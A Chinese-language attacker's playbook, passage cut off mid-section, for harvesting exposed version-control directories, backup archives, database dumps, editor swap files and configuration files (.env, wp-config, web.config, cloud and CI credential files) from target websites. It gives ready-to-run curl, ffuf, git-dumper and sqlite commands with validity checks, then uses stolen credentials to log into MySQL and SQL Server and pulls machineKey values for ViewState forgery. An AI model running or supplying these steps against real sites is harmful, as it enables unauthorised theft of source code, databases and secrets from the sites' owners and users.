# SOURCE-LEAK — 源码与备份泄露收割作战卡

**本卡定位**：不用任何凭据，把站点残留的版本库 / 备份包 / 配置 / 构建产物变成完整源码、库口令与云密钥。通用备份字典命中极少（备份下载路径实测 9 个、`.git` 泄露 15 个），但命中一个就顶几天逆向。
**覆盖**：git/svn/hg/bzr → 备份与临时文件 → 敏感配置 → IDE 残留 → 源码内密钥 → 上传/遍历取源 → 取到之后怎么榨 → 一条命令自动化 → 响应码决策表。每节给**完整命令 + 是否真泄露的判据**。
**占位符**：`[DOM]`域名、`[URL]`根 URL、`[IP]`目标 IP、`[WORDLIST]`字典绝对路径、`[OUT]`loot 根、`[UA]`浏览器 UA。标 `[目标]` 的在已拿 shell 的机器跑，其余在攻击机。

---
## 一、版本控制泄露
### 1.1 `.git` 三探针定生死

```bash
curl -sS -m 8 -A '[UA]' "[URL]/.git/HEAD" -D -          # 真: ref: refs/heads/master
curl -sS -m 8 -A '[UA]' "[URL]/.git/config"             # 真: [core] / repositoryformatversion / remote url
for p in .git/HEAD .git/config .git/index .git/logs/HEAD .git/packed-refs .git/COMMIT_EDITMSG; do
  printf '%-20s ' "$p"; curl -sS -o /dev/null -m 6 -A '[UA]' \
   -w '%{http_code} %{size_download} %{content_type}\n' "[URL]/$p"; done
```

```bash
# 探针 B：一次打全路径形态（大小写 / 尾斜杠 / 双斜杠 / 编码点），排除 WAF 只拦一种写法
for p in .git/HEAD .Git/HEAD .GIT/HEAD .git/head .git/HEAD/ .git//HEAD .%67it/HEAD ".git%2fHEAD"; do
  printf '%-14s ' "$p"
  curl -sS -m 6 -A '[UA]' -b cj.txt -c cj.txt -o /dev/null \
       -w '%{http_code} %{size_download} %{content_type} %{redirect_url}\n' "[URL]/$p"
done
# 探针 C：拉回 HEAD + ref + 一个对象，本地 zlib 解一遍再定论（不信状态码只信字节）
mkdir -p probe/.git/objects
curl -sS -m 8 -A '[UA]' "[URL]/.git/HEAD" -o probe/.git/HEAD
SHA=$(awk '{print $2}' probe/.git/HEAD | sed 's#refs/heads/##')
curl -sS -m 8 -A '[UA]' "[URL]/.git/refs/heads/$SHA" -o probe/.git/ref.txt
curl -sS -m 8 -A '[UA]' "[URL]/.git/objects/${SHA:0:2}/${SHA:2}" -o probe/obj
python3 -c "import zlib;print(zlib.decompress(open('probe/obj','rb').read())[:60])"   # b'commit ...' 或 b'tree ...'
# 变体：目录禁列但文件可读时走 brute 模式，不依赖目录列表
githacker --brute --url "[URL]/.git/" --output-folder "[OUT]/git"
```

判据：body 是 `ref: refs/heads/…` 才算命中；`<!DOCTYPE`/`<html` = SPA fallback；`HEAD` 403 但 `config` 200 = 目录禁列、文件可读，别用 `wget -r`。
### 1.2 完整恢复（三工具按环境选）

```bash
pipx install git-dumper
git-dumper -j 8 -r 3 --timeout 15 --user-agent '[UA]' "[URL]/.git/" "[OUT]/git/[DOM]"
pip install GitHacker
githacker --url "[URL]/.git/" --output-folder "[OUT]/git"
githacker --brute --url "[URL]/.git/" --output-folder "[OUT]/git"     # 目录禁列时必开
githacker --brute --url-file targets.txt --output-folder "[OUT]/git"  # 批量
python GitHack.py "[URL]/.git/"                                       # 老站兼容
```
WAF 后面把 `-j` 降到 2，否则秒封。恢复后五件事（被删的密钥全在历史里）：

```bash
cd "[OUT]/git/[DOM]" || cd "[OUT]/git"/*/
git log --oneline --all | head -50; git branch -a; git stash list
git stash show -p stash@{0}; git reflog | head -30
git log -p --all -S 'password' --oneline | head -100
git log -p --all -S 'secret'  --oneline | head -100
git log -p --all --diff-filter=D --name-only | sort -u | head -50
```
### 1.3 只泄露一部分：手工 walk 五步

```bash
BR=$(curl -s "[URL]/.git/HEAD" | awk '{print $2}')                  # refs/heads/master
SHA=$(curl -s "[URL]/.git/$BR" | tr -d '[:space:]')
[ -z "$SHA" ] && SHA=$(curl -s "[URL]/.git/packed-refs" | grep ' refs/heads/' | head -1 | awk '{print $1}')
mkdir -p rec/.git/objects/${SHA:0:2}
curl -s -o rec/.git/objects/${SHA:0:2}/${SHA:2} "[URL]/.git/objects/${SHA:0:2}/${SHA:2}"
python3 -c "import zlib,glob;print(zlib.decompress(open(glob.glob('rec/.git/objects/*/*')[0],'rb').read())[:120])"
cd rec && git init -q && git checkout -q -f "$SHA"                  # 对象齐了自动还原全树
curl -s "[URL]/.git/objects/info/packs"                             # 缺对象时看 pack 名
```
坑：`.git/index` 不是权威（实测 3984 条目只覆盖 56 个目录，且缺 gitignore 文件），以 `commit→tree→blob` 为准；解析 index 时 `total=62+len(path)`、`pad=8-(total%8)`，`pad==0` 要补 8 不是 0；`.gitignore` 掉的 `config.php` 不在仓库里，线上直访是 200 空 body（被 PHP 执行），拿源码 ≠ 拿库密。

补救优先级：`config`（转场自建 GitLab）> `packed-refs` > `logs/refs/heads/*` > `objects/info/packs` > `index`。

```bash
curl -s "http://[IP]/api/v4/projects?per_page=100" | jq -r '.[].http_url_to_repo'   # GitLab 公开项目免鉴权
git clone "http://[IP]/<ns>/<repo>.git"
```
### 1.4 `.svn` 两世代两打法

```bash
curl -s "[URL]/.svn/entries" | head -40                    # <1.7: 明文/XML，含文件名清单
curl -s "[URL]/.svn/wc.db" -o wc.db && file wc.db          # >=1.7: SQLite 3.x database
sqlite3 wc.db ".tables"                                    # NODES REPOSITORY WCROOT
sqlite3 wc.db "select local_relpath,checksum,translated_size from NODES where kind='file' limit 20;"
sqlite3 wc.db "select root from REPOSITORY;"               # 仓库根，能直接 svn co
sqlite3 wc.db "select replace(checksum,'\$sha1\$','') from NODES where kind='file';" | while read h; do
  mkdir -p pristine/${h:0:2}; curl -s "[URL]/.svn/pristine/${h:0:2}/${h:2}.svn-base" -o pristine/${h:0:2}/${h:2}.svn-base; done
python3 svn-extractor.py -u "[URL]/.svn/" -o "[OUT]/svn"   # anantshri/svn-extractor
```
判据：`wc.db` 能 `.tables` 出 `NODES/REPOSITORY/WCROOT` = 真；`entries` 只有 HTML、`wc.db` 0 字节 = 假阳性。`pristine/<2>/<38>.svn-base` 是明文源文件，拿到即逐个文件级源码。
### 1.5 `.hg`（Mercurial）

```bash
curl -s "[URL]/.hg/requires"          # 真: dotencode/fncache/revlogv1/store 纯文本行
curl -s "[URL]/.hg/hgrc"              # 真: [paths] default = http://...
curl -s "[URL]/.hg/store/fncache"     # 每行一个被跟踪文件的逻辑路径（最有价值）
hg clone "http://[DOM]/" "[OUT]/hg/[DOM]"; hg log -r : --template '{rev} {desc|firstline}\n' | head -30
curl -s "[URL]/.hg/store/data/config.php.i" -o c.i && python3 -c "d=open('c.i','rb').read();print('revlog v1' in d[:64],len(d))"
```

```bash
# 探针：requires / 00changelog.i / dirstate 一起看，只看 `.hg/` 200 会误判
for p in .hg/requires .hg/hgrc .hg/store/00changelog.i .hg/store/00changelog.d .hg/store/phaseroots \
         .hg/dirstate .hg/store/fncache .hg/branch .hg/last-message.txt .hg/store/data; do
  printf '%-32s ' "$p"
  curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "[URL]/$p"
done
# 全量拉：hg clone 走只读 HTTP 协议，需 .hg/store 可读；-U 只取历史不铺工作区，快 3 倍
hg clone -U "http://[DOM]/" "[OUT]/hg/[DOM]"
hg -R "[OUT]/hg/[DOM]" log -r 'reverse(all())' --template '{rev} {node|short} {date|isodate} {desc|firstline}\n' | head -40
hg -R "[OUT]/hg/[DOM]" cat -r tip path/to/config.php       # 单文件直取，不 checkout
hg -R "[OUT]/hg/[DOM]" revert --all --no-backup           # 有工作区时一次铺开全树
# 变体：clone 被 strip 时手工取 revlog（store 里路径分隔符 `/` 编码成 `_`）
curl -s "[URL]/.hg/store/data/app_config.php.i" -o cfg.i
python3 -c "d=open('cfg.i','rb').read();print(d[:4].hex(),len(d),b'config.php' in d[:200])"
```

判据：`requires` + `store/00changelog.i` 同时 200 且 `fncache` 能读真实路径 = 真；只有 `.hg/` 目录 200 不足以定论。
### 1.6 `.bzr`（Bazaar/Breezy）

```bash
curl -s "[URL]/.bzr/README"               # This is a Bazaar ... branch
curl -s "[URL]/.bzr/branch-format"        # Bazaar-NG branch, format 7
curl -s "[URL]/.bzr/branch/last-revision" # <revno> <revision-id>
brz branch "http://[DOM]/" "[OUT]/bzr/[DOM]"; brz log -l 20 -v     # 旧名 bzr
```

```bash
# 探针：branch-format 之外再验 last-revision + repository/format，只有目录 403 不算
for p in .bzr/README .bzr/branch-format .bzr/branch/last-revision .bzr/repository/format \
         .bzr/checkout/format .bzr/branch/branch.conf .bzr/repository/pack-names .bzr/ignore; do
  printf '%-34s ' "$p"
  curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$p"
done
# 全量拉：旧名 bzr（Bazaar）、新名 brz（Breezy），参数一致
brz branch "http://[DOM]/" "[OUT]/bzr/[DOM]"
bzr branch "http://[DOM]/" "[OUT]/bzr/[DOM]-legacy" 2>/dev/null       # 老环境只有 bzr
brz log -l 20 -v "[OUT]/bzr/[DOM]"                                    # 近 20 条带 diff 摘要
bzr log --forward -n 0 "[OUT]/bzr/[DOM]" | grep -E '^(revno|committer|timestamp|message):' | head -40
brz export -r -1 "[OUT]/bzr/[DOM]" "[OUT]/bzr/export/"                # 最新版全树导出
# 变体：branch 目录不可写时改轻量 checkout，只读拉一份工作区
brz checkout --lightweight "http://[DOM]/" "[OUT]/bzr/co-[DOM]"
```

判据：`branch-format` 含 `Bazaar-NG`/`Breezy` 单行 = 真；只有 `.bzr/` 403 不算。
### 1.7 版本控制判据总表

| 系统 | 硬指纹（逐字） | 假阳性 | 取源 |
|---|---|---|---|
| git | `HEAD`=`ref: refs/heads/…`；`config` 含 `[core]`；对象 zlib 解出 `commit <size>\0tree` | 200+HTML；index 有而对象 404 | git-dumper/GitHacker/手工 walk |
| svn | `wc.db` 是 SQLite 且三张表齐；或 `entries` 第 2 行是数字 | entries 是 HTML；wc.db 0 字节 | `NODES`+pristine |
| hg | `requires` 纯文本 + `store/00changelog.i` 200 | 只有目录 200 | `hg clone`/fncache |
| bzr | `branch-format` 含 `Bazaar-NG` | 只有 `.bzr/` 403 | `bzr branch` |

拿到 **config + HEAD + 至少一个能解出对象的 commit hash** 才算真泄露；只读到目录列表的一律按未验证处理。

```bash
# 四系统一次判死：状态码 + 体积 + 首字节全落盘，"目录 200"不当泄露
chk(){ curl -sS -m 8 -A '[UA]' -D /tmp/h.$$ -o /tmp/b.$$ "[URL]/$1"
       printf '%-28s %s %8s %s\n' "$1" "$(head -1 /tmp/h.$$ | awk '{print $2}')" \
         "$(stat -c%s /tmp/b.$$)" "$(head -c 4 /tmp/b.$$ | xxd -p)"; }
for p in .git/HEAD .git/config .git/objects/info/packs .svn/wc.db .svn/entries \
         .hg/requires .hg/store/00changelog.i .bzr/branch-format .bzr/branch/last-revision; do chk "$p"; done
# 同哈希断言：与首页 sha256 相同 = SPA fallback，四系统一起排除
BASE=$(curl -s -A '[UA]' "[URL]/" | sha256sum | cut -d' ' -f1)
for p in .git/config .git/HEAD .svn/entries .hg/requires .bzr/README; do
  H=$(curl -s -A '[UA]' "[URL]/$p" | sha256sum | cut -d' ' -f1)
  [ "$H" = "$BASE" ] && echo "FAKE  $p (fallback)" || echo "REAL? $p"
done
# 逐系统按指纹断言，一条命令给出结论行
curl -s "[URL]/.git/HEAD"          | grep -q '^ref: refs/heads/'          && echo 'git  真: HEAD 是 ref 行'
curl -s "[URL]/.svn/wc.db"         | head -c 15 | grep -q 'SQLite format 3' && echo 'svn  真: wc.db 是 SQLite'
curl -s "[URL]/.hg/requires"       | grep -qE '^(revlogv1|store|fncache|dotencode)' && echo 'hg   真: requires 纯文本'
curl -s "[URL]/.bzr/branch-format" | grep -qE 'Bazaar-NG|Breezy'          && echo 'bzr  真: branch-format'
```

---
## 二、备份与临时文件
### 2.1 后缀矩阵：用已确认存在的文件当基名

实测 `index.php` 旁边躺着 `index.php.bak`，所以拿真实入口扩后缀，命中率比凭空猜 `backup.zip` 高一个数量级。

```bash
BASE=(index.php index.html config.php .env wp-config.php app.js web.config)
SUF=(bak Bak BAK old orig save swp swo un~ copy tmp txt bkp backup 1 2 rar zip tar.gz 7z)
for b in "${BASE[@]}"; do for s in "${SUF[@]}"; do
  printf '%-38s ' "$b.$s"
  curl -s -o /dev/null -m 5 -A '[UA]' -w '%{http_code} %{size_download}\n' "[URL]/$b.$s"
done; done | awk '$2==200 && $3>500'
# 隐藏式临时文件单列（带前导点）
for b in index.php config.php .env app.py main.py; do for p in ".$b.swp" ".$b.swo" ".$b.swn" ".$b.un~" "$b~" ".$b~" "#$b#" ".$b.sav" "${b}___jb_tmp___" "${b}___jb_old___"; do
  [ "$(curl -s -o /dev/null -m 5 -A '[UA]' -w '%{http_code}' "[URL]/$p")" = 200 ] && echo "HIT $p"; done; done
```
### 2.2 压缩包备份：整站搬

```bash
cat > www.txt <<'EOF'
www.zip web.zip site.zip html.zip htdocs.zip public_html.zip wwwroot.zip www.tar.gz web.tar.gz
site.tar.gz backup.zip bak.zip wwwroot.rar web.rar backup.rar old.zip dist.zip src.zip source.zip
code.zip app.zip admin.zip h5.zip tma.zip dist2.zip [DOM].zip [DOM].tar.gz [DOM].rar [DOM].7z
2023.zip 2024.zip 2025.zip 20240101.zip backup2024.zip site_backup.zip wwwroot.tgz upload.zip
EOF
ffuf -u "[URL]/FUZZ" -w www.txt -mc 200,206,301,302 -fs 0 -t 20 -rate 30 -H 'User-Agent: [UA]' \
     -of json -o "[OUT]/http/www.json"
```
### 2.3 数据库备份：命中即整库

```bash
cat > db.txt <<'EOF'
db.sql dump.sql backup.sql data.sql database.sql mysql.sql test.sql 1.sql a.sql db.sql.gz dump.sql.gz
backup.sql.gz db.tar.gz backup.mdb data.mdb database.mdb dump.rdb appendonly.aof oracle.dmp exp.dmp
full.dmp db.sqlite db.sqlite3 data.db
EOF
ffuf -u "[URL]/FUZZ" -w db.txt -mc 200,206 -fs 0 -t 15 -rate 20 -of json -o "[OUT]/http/db.json"
curl -s "[URL]/dump.sql.gz" -o - | head -c 4 | xxd          # 1f 8b = gzip
curl -s "[URL]/dump.sql" | head -c 200                      # CREATE TABLE / INSERT INTO / -- MySQL dump
```
### 2.4 编辑器临时文件：单文件命中的最高形态

```bash
curl -s "[URL]/.index.php.swp" -o index.php.swp && file index.php.swp   # Vim swap file, version 7.4
vim -r index.php.swp            # 进去 :w index.php.recovered，swp 里是整个缓冲区
strings -n 8 index.php.swp | head -40
curl -s "[URL]/index.php~" -o index.php~                 # emacs 备份
curl -s "[URL]/.#index.php" -o lock.txt                  # emacs 锁文件（符号链接文本）
curl -s "[URL]/index.php#autosave#" -o autosave
curl -s "[URL]/config.php___jb_old___" -o c.old          # JetBrains 影子文件
curl -s "[URL]/config.php___jb_tmp___" -o c.tmp
```
### 2.5 200+ 条后缀字典（生成法 + 前 40 条）

`5 基名 × 51 后缀 = 255 条`，再叠隐藏式前缀即 400+：

```bash
gen() { for b in "$@"; do for s in bak Bak BAK old Old orig save sav swp swo swn un~ copy Copy tmp temp \
  txt bkp backup Backup back 1 2 3 001 0001 2023 2024 2025 0101 20240101 dist disabled rename renamed \
  new New test Test dev log ini conf config php html zip tar tar.gz tgz gz rar 7z sql json xml yml yaml db sqlite; \
  do echo "$b.$s"; done; done; }
gen index.php index.html config.php .env wp-config.php > [WORDLIST]      # 255 条
```
前 40 条（可直接当字典头）：`index.php.bak / .Bak / .BAK / .old / .orig / .save / .swp / .swo / .swn / .un~ / .copy / .tmp / .txt / .bkp / .backup / .1 / .2 / .001 / .2024 / .20240101 / .dist / .disabled / .rename / .new / .test / .log / .zip / .gz / .sql`，`config.php.bak/.old/.orig/.txt/.swp/.save/.1`，`.env.bak/.old/.save/.production`。

```bash
# 生成后先自查条数与去重，再喂 ffuf（重复条目白烧请求配额，也拉高被封概率）
gen index.php index.html config.php .env wp-config.php app.js web.config > [WORDLIST]
wc -l < [WORDLIST]; sort -u [WORDLIST] | wc -l                     # 两数相等才算干净
# 变体 A：叠隐藏式前后缀（.index.php.bak / index.php~ / #index.php# / index.php.swp）
awk '{print "."$0; print $0"~"; print "#"$0"#"}' [WORDLIST] | sort -u > [WORDLIST].hidden
cat [WORDLIST] [WORDLIST].hidden | sort -u > [WORDLIST].all
# 变体 B：拿首页真实文件名做笛卡尔积，命中率比凭空猜高一档
curl -s -A '[UA]' "[URL]/" | grep -oE 'href="[^"]+\.(php|js|zip|tar\.gz)"' | cut -d'"' -f2 | sort -u | head -20 \
 | while read -r b; do for s in bak Bak old orig swp save 1 txt zip tar.gz 7z rar sql; do
     echo "${b##*/}.$s"; echo "${b#/}.$s"; done; done | sort -u >> [WORDLIST].all
ffuf -u "[URL]/FUZZ" -w [WORDLIST].all -mc 200,206 -fs 0 -t 30 -rate 40 \
     -H 'User-Agent: [UA]' -of json -o "[OUT]/http/suffix.json"
```

### 2.6 判据：备份是不是真的

```bash
chk() { curl -s -A '[UA]' "$1" -o /tmp/f; echo "== $1 $(stat -c%s /tmp/f)B"; file -b /tmp/f; head -c 4 /tmp/f|xxd|head -1; }
H=$(curl -s "[URL]/" | sha256sum | cut -d' ' -f1)
[ "$(curl -s "[URL]/www.zip" | sha256sum | cut -d' ' -f1)" = "$H" ] && echo FAKE-fallback || echo DIFF-真文件
```

| 判定项 | 真泄露 | 假阳性 |
|---|---|---|
| 状态码 | 200（206 = 支持 Range，可分段拉大包） | 200 同 SPA fallback |
| `Content-Length` | **> 1000** 且与首页体积不同 | 等于首页体积 |
| 首字节 | `PK\x03\x04` / `1f 8b` / `Rar!` / `7z¼¯'` / `SQLite format 3` | `<!DO` / `<htm` |
| SQL 特征 | `CREATE TABLE`/`INSERT INTO`/`DROP TABLE` | `<script>` |
| 哈希 | 与首页 sha256 不同 | 与首页相同 |

```bash
# 逐条判定：状态码 / 体积 / 首字节 / MIME / 与首页哈希比对，五项全过才算真
BASE=$(curl -s -A '[UA]' "[URL]/" | sha256sum | cut -d' ' -f1)
judge(){ f=/tmp/j.$$; code=$(curl -sS -m 10 -A '[UA]' -o "$f" -w '%{http_code}' "$1")
  sz=$(stat -c%s "$f"); h=$(sha256sum "$f" | cut -d' ' -f1)
  printf '%-58s %s %9s %-10s %-28s %s\n' "$1" "$code" "$sz" \
    "$(head -c 4 "$f" | xxd -p)" "$(file -b "$f" | cut -c1-26)" "$([ "$h" = "$BASE" ] && echo FAKE || echo DIFF)"; }
for u in "[URL]/www.zip" "[URL]/www.tar.gz" "[URL]/db.sql" "[URL]/dump.sql.gz" "[URL]/backup.rar"; do judge "$u"; done
# 大包不整下：先取尾 16 字节看 EOCD，再按 Range 分段
curl -s -H 'Range: bytes=-16' "[URL]/www.zip" | xxd | tail -2          # 50 4b 05 06 = EOCD
curl -s -H 'Range: bytes=0-3' "[URL]/dump.sql.gz" | xxd               # 1f 8b 08 = gzip
curl -s -r 0-1048575 "[URL]/www.zip" -o part1.bin -D - | head -12     # 206 = 支持分段
head -c 400 part1.bin | grep -Ea 'CREATE TABLE|INSERT INTO|-- MySQL dump|<\?php'
```

---
## 三、敏感配置文件
### 3.1 `.env` 全家桶

```bash
cat > env.txt <<'EOF'
.env .env.bak .env.old .env.save .env.swp .env.local .env.dev .env.development .env.prod .env.production
.env.staging .env.test .env.example .env.dist .env.backup .env.vault .envrc env env.js env.json
config/.env api/.env backend/.env app/.env .env.production.local
EOF
ffuf -u "[URL]/FUZZ" -w env.txt -mc 200 -fs 0 -t 10 -rate 10 -of json -o "[OUT]/http/env.json"
curl -s "[URL]/.env" | grep -Eai 'pass|pwd|key|secret|token|dsn|://'
```
价值序：`APP_KEY`/`JWT_SECRET`（伪造令牌）> `DB_*`（直连库）> 三方 key（可验活）> `REDIS_*`/`MAIL_*`（内网定位）。

```bash
# 变体 A：框架专属路径（Laravel/Nuxt/Next/Django 各有自己的 .env 落点，根目录不是唯一）
for p in .env .env.local .env.production .env.production.local .env.development.local \
         backend/.env api/.env server/.env config/.env app/.env web/.env www/.env; do
  printf '%-30s ' "$p"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "[URL]/$p"; done
# 变体 B：拉回本地按 KEY=VALUE 解析（去 export、去注释引号），再按前缀分档
curl -s "[URL]/.env" | sed -E 's/^export[[:space:]]+//; s/[[:space:]]*#.*$//' | grep -E '^[A-Z0-9_]+=' > env.parsed
grep -Ei '^(APP_KEY|APP_SECRET|JWT_SECRET|SECRET_KEY|DB_|REDIS_|MAIL_|S3_|AWS_|OSS_|COS_|SMTP_)' env.parsed
# 变体 C：与 .env.example 做差集，只留真实值（模板里全是占位串，差集即真凭据）
curl -s "[URL]/.env.example" > env.example
diff <(sort env.example) <(sort env.parsed) | grep '^>'
curl -s "[URL]/.env" | grep -E '^(APP_KEY|JWT_SECRET)=' | cut -d= -f2 | base64 -d 2>/dev/null | head -3
```

### 3.2 框架配置文件名

```bash
cat > conf.txt <<'EOF'
config.php config.inc.php configuration.php config/config.php config/database.php
application/config/database.php includes/config.php inc/config.php settings.py local_settings.py
settings/local.py config/settings.py application.properties application.yml application-prod.yml
application-dev.yml bootstrap.yml bootstrap.properties config.json parameters.yml database.yml
config/database.yml web.config Web.config appsettings.json appsettings.Production.json config.ini php.ini my.cnf
nginx.conf httpd.conf
EOF
ffuf -u "[URL]/FUZZ" -w conf.txt -mc 200 -fs 0 -t 10 -rate 10 -of json -o "[OUT]/http/conf.json"
```
### 3.3 `wp-config.php`：WordPress 的 DB 凭据单点

```bash
for p in wp-config.php.bak wp-config.php~ wp-config.php.save wp-config.php.old wp-config.txt \
         wp-config.php.swp .wp-config.php.swp wp-config.php.disabled; do
  echo "$(curl -s -m 5 "[URL]/$p" | wc -c)  $p"; done
curl -s "[URL]/wp-config.php.bak" | grep -E "DB_(NAME|USER|PASSWORD|HOST)|AUTH_KEY|SECURE_AUTH"
```

```bash
# 变体 A：路径形态 × 后缀 笛卡尔积（根目录不是唯一落点，子站/子目录各有一份）
for d in "" wp/ blog/ wordpress/ htdocs/ public_html/ site/ www/; do
  for f in wp-config.php.bak wp-config.php~ wp-config.php.old wp-config.php.save wp-config.php.txt \
           wp-config.php.disabled wp-config.php.orig wp-config.php.swp .wp-config.php.swp; do
    c=$(curl -s -m 5 -A '[UA]' "[URL]/$d$f"); [ ${#c} -gt 120 ] && echo "HIT /$d$f (${#c}B)"
  done; done
# 变体 B：拿到 DB_* 直接连，不手工抄（口令带 $ / ' / 空格也不炸）
eval "$(curl -s "[URL]/wp-config.php.bak" | grep -E "define\(\s*'DB_(NAME|USER|PASSWORD|HOST)'" \
       | sed -E "s/.*'DB_([A-Z]+)',\s*'([^']*)'.*/WPDB_\1='\2'/")"
mysql -h"${WPDB_HOST:-localhost}" -u"$WPDB_USER" -p"$WPDB_PASSWORD" "$WPDB_NAME" -e 'show tables; show grants;'
# 变体 C：有 wp-cli 落地就整站导出（含插件源码与用户表，比单读配置省事）
wp --allow-root --path=/var/www/html db export /tmp/wp.sql --add-drop-table
wp --allow-root --path=/var/www/html user list --fields=ID,user_login,user_pass,user_email
wp --allow-root --path=/var/www/html plugin list --status=active
```

判据：能读到 `define( 'DB_PASSWORD', '...' )` 的字面量才算拿到；只有一行注释 = 截断，别当成功。
### 3.4 .NET：`web.config` / `appsettings.json`

```bash
curl -s "[URL]/web.config" | grep -Ei 'connectionString|password|appSettings|machineKey'
curl -s "[URL]/appsettings.json" | jq . 2>/dev/null | grep -Ei 'connection|secret|key|password'
curl -s "[URL]/appsettings.Production.json" | head -40
```
`machineKey` 的 `validationKey` 可直接伪造 ViewState；旁路 `/bin/*.dll`（反编译全逻辑）、`/elmah.axd`（异常日志含连接串）、`/trace.axd`。

```bash
# 变体 A：ASP.NET 专属路径形态（大小写 / 子目录 / 备份名 / 二进制旁路）
for p in web.config Web.config WEB.CONFIG web.config.bak web.config.old web.config.txt \
         admin/web.config api/web.config appsettings.json appsettings.Development.json \
         appsettings.Production.json appsettings.local.json bin/App.dll bin/App_Code.compiled \
         elmah.axd trace.axd; do
  printf '%-36s ' "$p"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$p"; done
# 取 machineKey 三件套，直接接 ViewState 伪造链
curl -s "[URL]/web.config" | tr -d '\r' | grep -Eoi '(validationKey|decryptionKey|decryption|validation|compatibilityMode)="[^"]*"'
xmllint --xpath '//machineKey/@*' - < <(curl -s "[URL]/web.config") 2>/dev/null
# 变体 B：connectionString 就地验活（别只截图就跑去横向）
curl -s "[URL]/appsettings.json" | jq -r '.ConnectionStrings | to_entries[] | "\(.key)=\(.value)"' | head -10
sqlcmd -S '[SQLHOST],1433' -U '[SQLUSER]' -P '[SQLPASS]' -Q 'select @@version; select db_name()' -C -l 5
```

### 3.5 容器编排：暴露内网拓扑

```bash
for p in docker-compose.yml docker-compose.yaml docker-compose.override.yml docker-compose.prod.yml Dockerfile; do
  echo "--- $p"; curl -s -m 5 "[URL]/$p" | head -30; done
```
重点字段：`environment` 里的 DB/Redis 口令、`ports` 映射、`depends_on` 的服务名（内网 DNS 名）。

```bash
# 变体 A：编排文件全家桶 + 子目录形态
for p in docker-compose.yml docker-compose.yaml docker-compose.override.yml docker-compose.prod.yml \
         docker-compose.dev.yml docker-compose.ci.yml compose.yml compose.yaml Dockerfile \
         .dockerignore .env.example docker/Dockerfile deploy/docker-compose.yml; do
  printf '%-34s ' "$p"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$p"; done
# 变体 B：拉回来用 yq 抽拓扑，比 grep 稳（缩进/换行/锚点都不影响）
curl -s "[URL]/docker-compose.yml" -o dc.yml
yq -r '.services | to_entries[] | [.key, (.value.image // "-"), ((.value.ports // []) | join(","))] | @tsv' dc.yml
yq -r '.services[].environment | select(. != null) | (type=="!!seq" ? .[] : to_entries[] | "\(.key)=\(.value)")' dc.yml \
  | grep -Ei 'pass|secret|token|key|dsn|://'
yq -r '.networks, .volumes, .services[].depends_on' dc.yml   # 网络名 = 内网 DNS 后缀；卷名 = 宿主路径线索
docker compose -f dc.yml config --services                   # 本地展开校验，顺带暴露锚点继承后的真值
```

### 3.6 云与包管理器凭据

```bash
cat > cred.txt <<'EOF'
.aws/credentials .aws/config .azure/accessTokens.json .azure/config .gcloud/credentials.db
service-account.json gcp-key.json credentials.json .npmrc .yarnrc .pypirc .netrc _netrc
.git-credentials .gitconfig .docker/config.json .kube/config kubeconfig .terraform/terraform.tfstate
terraform.tfstate terraform.tfstate.backup .s3cfg .boto .pgpass .my.cnf .ftpconfig .sftp-config.json
EOF
ffuf -u "[URL]/FUZZ" -w cred.txt -mc 200 -fs 0 -t 5 -rate 5 -of json -o "[OUT]/http/cred.json"
curl -s "[URL]/.aws/credentials" | grep -E 'aws_access_key_id|aws_secret_access_key'
curl -s "[URL]/.npmrc" | grep -E '_authToken|_auth|registry='
curl -s "[URL]/.docker/config.json" | jq -r '.auths | keys[]' 2>/dev/null
```
### 3.7 CI 配置：部署密钥与私有仓库地址

```bash
for p in .gitlab-ci.yml .github/workflows/deploy.yml .github/workflows/ci.yml Jenkinsfile .travis.yml \
         .circleci/config.yml azure-pipelines.yml bitbucket-pipelines.yml .drone.yml cloudbuild.yaml; do
  c=$(curl -s -m 5 "[URL]/$p"); [ ${#c} -gt 200 ] && { echo "=== $p"; echo "$c" | head -40; }; done
```
关键词：`secrets.`、`CI_REGISTRY_PASSWORD`、`AWS_SECRET_ACCESS_KEY`、`SSH_PRIVATE_KEY`、`kubectl config`。`.github/workflows/` 要先有仓库名——从 `.git/config` 的 remote url 或 `composer.json` 的 homepage 拿。

```bash
# 变体 A：CI 文件树遍历（GitLab / GitHub / Jenkins / Drone / Buildkite 全形态）
for p in .gitlab-ci.yml .github/workflows/deploy.yml .github/workflows/main.yml .github/workflows/ci.yaml \
         .github/workflows/release.yml Jenkinsfile .jenkins/Jenkinsfile .travis.yml .circleci/config.yml \
         azure-pipelines.yml bitbucket-pipelines.yml .drone.yml cloudbuild.yaml .buildkite/pipeline.yml \
         .woodpecker.yml .gitlab/ci/deploy.yml; do
  s=$(curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}' "[URL]/$p")
  case "$s" in "200 "[2-9][0-9][0-9]|"200 "[0-9][0-9][0-9][0-9]) echo "HIT $p ($s)";; esac; done
# 变体 B：先从 composer.json / package.json 反推仓库名，再打 workflows（GitHub 要求精确文件名）
REPO=$(curl -s "[URL]/composer.json" | jq -r '.homepage // .name // empty' | sed 's#https\?://[^/]*/##; s#/#-#g')
[ -n "$REPO" ] && curl -s "[URL]/.github/workflows/$REPO.yml" | head -40
# 变体 C：CI 变量常以 base64 落盘，解出来才是真值
curl -s "[URL]/.gitlab-ci.yml" | grep -Eoi '(CI_REGISTRY_PASSWORD|SSH_PRIVATE_KEY|AWS_SECRET_ACCESS_KEY)[:=][^ ]*' \
  | sed -E 's/^[^:=]*[:=] *//' | while read -r v; do echo "$v" | base64 -d 2>/dev/null || echo "$v"; done
```

### 3.8 配置类判据

```bash
curl -s "[URL]/config.php.bak" | grep -Eai 'pass|secret|token|key' \
  | grep -Evi 'changeme|your[-_]|example|xxx|<%|%>|\$\{'
```

| 命中内容 | 算真泄露 | 下一步 |
|---|---|---|
| `password=` 后跟非占位值 | 是 | 直连对应服务验一次 |
| `key/token/secret` 后跟 ≥16 位随机串 | 是 | 按 §5.6 验活 |
| `changeme`/`your-password`/`${DB_PASS}` | 否（模板） | 换下一个文件 |
| 只有 `<?php` + 空白 | 否（被 PHP 执行） | 换备份后缀重取 |

```bash
# 批量过滤模板值：占位串一次剔掉，只留疑真值（三个常见配置源一起过）
